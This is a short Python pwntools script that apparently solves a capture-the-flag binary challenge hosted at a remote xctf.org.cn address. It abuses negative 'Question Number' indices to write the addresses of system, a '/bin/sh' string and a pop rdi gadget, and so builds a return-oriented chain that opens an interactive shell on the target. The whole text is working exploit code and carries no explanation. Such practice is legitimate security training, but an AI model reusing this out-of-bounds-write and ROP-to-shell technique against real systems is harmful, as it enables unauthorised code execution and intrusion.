#!/usr/bin/env python3
from pwn import *

bin = "./pwn"
# p = process(bin)
p = remote("pwn-4bd98334b0.challenge.xctf.org.cn", 9999, ssl=True)

pop_rdi = 0x4012f1
bin_sh = 0x404078
system = 0x4012e0

p.sendlineafter(b"Question Number:", b"-1")
p.sendlineafter(b"Result:", str(system).encode())
p.sendlineafter(b"Question Number:", b"-2")
p.sendlineafter(b"Result:", str(bin_sh).encode())
p.sendlineafter(b"Question Number:", b"-3")
p.sendlineafter(b"Result:", str(pop_rdi).encode())

p.interactive()